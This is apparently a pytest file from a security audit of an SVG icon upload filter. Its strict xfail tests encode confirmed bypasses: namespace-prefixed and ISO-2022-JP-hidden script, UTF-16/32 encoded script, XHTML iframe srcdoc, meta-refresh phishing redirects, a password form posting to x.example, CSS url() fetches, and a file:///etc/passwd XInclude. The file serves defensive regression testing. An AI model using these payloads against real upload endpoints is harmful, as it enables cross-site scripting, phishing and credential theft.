"""Audit 12-03, phase 5: uploads and parsers.

Each strict xfail asserts the SAFE behaviour for one confirmed finding and
flips to XPASS (a CI failure) the moment the code is fixed; remove the marker
then. The findings, their range captures and the browser check are in
``docs/security/audit-1203/phase-5-uploads-parsers.md``.

The SVG cases are pure-function tests of ``services.storage_service``. Every
payload below was also sent through ``POST /api/admin/achievements/{id}/icon``
on the security range and, where the range's bucket took it, opened in
Chromium: the ones marked "runs" executed script on the Storage origin when
the object URL was opened directly, and did nothing inside ``<img>``.
"""
import codecs

import pytest
from fastapi import HTTPException

SVG_OPEN = (b'<svg xmlns="http://www.w3.org/2000/svg" '
            b'xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 64 64">')
SVG_CLOSE = b"</svg>"
XHTML = b'xmlns:h="http://www.w3.org/1999/xhtml"'
SCRIPT_DOC = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">'
              "<script>alert(document.domain)</script></svg>")


def _svg(inner: bytes) -> bytes:
    return SVG_OPEN + inner + SVG_CLOSE


def _refused(svg: bytes) -> bool:
    from services.storage_service import validate_icon
    try:
        validate_icon(svg, "image/svg+xml")
    except HTTPException as exc:
        assert exc.status_code == 400
        return True
    return False


# ── controls: what the filter does refuse today (these pass) ────────────────


@pytest.mark.parametrize("svg", [
    SCRIPT_DOC.encode(),
    _svg(b'<foreignObject><body xmlns="http://www.w3.org/1999/xhtml"/></foreignObject>'),
    SVG_OPEN[:-1] + b' onload="alert(1)">' + SVG_CLOSE,
    _svg(b'<a href="java&Tab;script:alert(1)"><rect/></a>'),
    b'<?xml-stylesheet type="text/xsl" href="https://x.example/a.xsl"?>' + _svg(b""),
    b'<!DOCTYPE svg [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;&a;">]>' + _svg(b"<text>&b;</text>"),
    _svg(b'<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd"/>'),
])
def test_control_the_plain_forms_are_refused(svg):
    assert _refused(svg)


def test_control_an_ordinary_icon_is_accepted():
    assert not _refused(_svg(b'<style>.a{fill:url(#g)}</style><rect class="a" width="64" height="64"/>'))


# ── AUD-P5-01: script the tag-name pattern does not see ─────────────────────


@pytest.mark.xfail(strict=True, reason="AUD-P5-01: a namespace prefix or an ISO-2022-JP escape hides <script> from the SVG filter")
@pytest.mark.parametrize("svg", [
    # runs: the prefix is bound to the SVG namespace, so this IS an SVG <script>
    b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg" '
    b'viewBox="0 0 64 64"><s:script>alert(document.domain)</s:script></svg>',
    # runs: an XHTML <script> inside an SVG document
    _svg(b"<h:script " + XHTML + b">alert(document.domain)</h:script>"),
    # runs: a srcdoc frame is same-origin with the document that holds it
    _svg(b"<h:iframe " + XHTML + b' srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"/>'),
    # runs: the browser drops the escape sequence while decoding, leaving <script>
    b'<?xml version="1.0" encoding="ISO-2022-JP"?>'
    + _svg(b"<scr\x1b(Bipt>alert(document.domain)</scr\x1b(Bipt>"),
], ids=["svg-prefix-script", "xhtml-prefix-script", "xhtml-iframe-srcdoc", "iso-2022-jp-escape"])
def test_aud_p5_01_an_svg_icon_with_hidden_script_is_refused(svg):
    assert _refused(svg)


@pytest.mark.xfail(strict=True, reason="AUD-P5-01: prefixed XHTML elements (meta refresh, form, embed, object) pass the SVG filter")
@pytest.mark.parametrize("inner", [
    # redirects the tab on direct navigation (confirmed in Chromium)
    b"<h:meta " + XHTML + b' http-equiv="refresh" content="0;url=https://x.example/phish"/>',
    b"<h:form " + XHTML + b' action="https://x.example/c"><h:input name="password"/></h:form>',
    b"<h:embed " + XHTML + b' src="https://x.example/e"/>',
    b"<h:object " + XHTML + b' data="https://x.example/o"/>',
], ids=["meta-refresh", "form", "embed", "object"])
def test_aud_p5_01_an_svg_icon_with_embedded_html_is_refused(inner):
    assert _refused(_svg(inner))


# ── AUD-P5-02: UTF-16 / UTF-32 never reach the active-content patterns ──────


@pytest.mark.xfail(strict=True, reason="AUD-P5-02: the active-content check reads bytes as ASCII, so UTF-16/32 script is invisible to it")
@pytest.mark.parametrize("svg", [
    codecs.BOM_UTF16_LE + SCRIPT_DOC.encode("utf-16-le"),
    codecs.BOM_UTF16_BE + SCRIPT_DOC.encode("utf-16-be"),
    ('<?xml version="1.0" encoding="UTF-16LE"?>' + SCRIPT_DOC).encode("utf-16-le"),
    ('<?xml version="1.0" encoding="UTF-16BE"?>' + SCRIPT_DOC).encode("utf-16-be"),
    codecs.BOM_UTF32_LE + SCRIPT_DOC.encode("utf-32-le"),
], ids=["utf16le-bom", "utf16be-bom", "utf16le-decl", "utf16be-decl", "utf32le-bom"])
def test_aud_p5_02_the_active_content_check_itself_sees_utf16_script(svg):
    """Today these uploads are refused only because the square-viewBox check
    cannot find ``<svg`` in the bytes. The check that exists to find script
    must find it, whatever the document's encoding."""
    from services.storage_service import _svg_has_active_content
    assert _svg_has_active_content(svg)


def test_aud_p5_02_control_utf16_is_refused_today_by_the_square_check_only():
    from services.storage_service import _svg_has_active_content, _svg_is_square
    svg = codecs.BOM_UTF16_LE + SCRIPT_DOC.encode("utf-16-le")
    assert not _svg_has_active_content(svg)  # the finding
    assert not _svg_is_square(svg)           # the accident that hides it
    assert _refused(svg)


# ── AUD-P5-03: CSS url() reaches other hosts ────────────────────────────────


@pytest.mark.xfail(strict=True, reason="AUD-P5-03: CSS url() / @import to another host passes the SVG filter")
@pytest.mark.parametrize("inner", [
    b'<style>@import url("https://x.example/a.css");</style>',
    b'<style>@import "https://x.example/a.css";</style>',
    b'<rect width="64" height="64" style="fill:url(https://x.example/p.svg#g)"/>',
    b'<rect width="64" height="64" filter="url(https://x.example/f.svg#f)"/>',
    b'<rect width="64" height="64" fill="url(https://x.example/p.svg#g)"/>',
    b"<style>svg{background:url(https://x.example/track.png)}</style>",
    b"<style>@font-face{font-family:x;src:url(https://x.example/f.woff)}</style>",
], ids=["import-url", "import-string", "style-attr", "filter-attr", "fill-attr",
        "background", "font-face"])
def test_aud_p5_03_an_svg_icon_that_fetches_through_css_is_refused(inner):
    assert _refused(_svg(inner))


# ── AUD-P5-04: the icon is stored before the achievement is looked up ───────


@pytest.mark.xfail(strict=True, reason="AUD-P5-04: the icon object is written under a free-text id before the achievement is checked")
def test_aud_p5_04_an_icon_for_no_achievement_writes_nothing(monkeypatch):
    """``achievement_id`` is a free-text path parameter that becomes the
    object name (``achievement-icons/<id>.svg``, upsert). On the range a
    made-up id stored the object and THEN answered 500 from the row update."""
    from models import AchievementIconBody
    from services.admin import achievements
    from services.admin.errors import AdminError

    written = []
    monkeypatch.setattr(achievements, "upload_achievement_icon",
                        lambda aid, data, ctype: written.append(aid) or "http://storage/x")

    class _NoSuchRow:
        def select(self, *a, **k):
            return []

        def update(self, *a, **k):
            return []

    monkeypatch.setattr(achievements, "table", lambda name: _NoSuchRow())
    monkeypatch.setattr(achievements, "log_admin_action", lambda **k: None)
    import base64
    body = AchievementIconBody(
        file_base64=base64.b64encode(_svg(b"")).decode(), content_type="image/svg+xml")
    with pytest.raises(AdminError):
        achievements.upload_icon("not-an-achievement", body, actor="admin")
    assert written == []
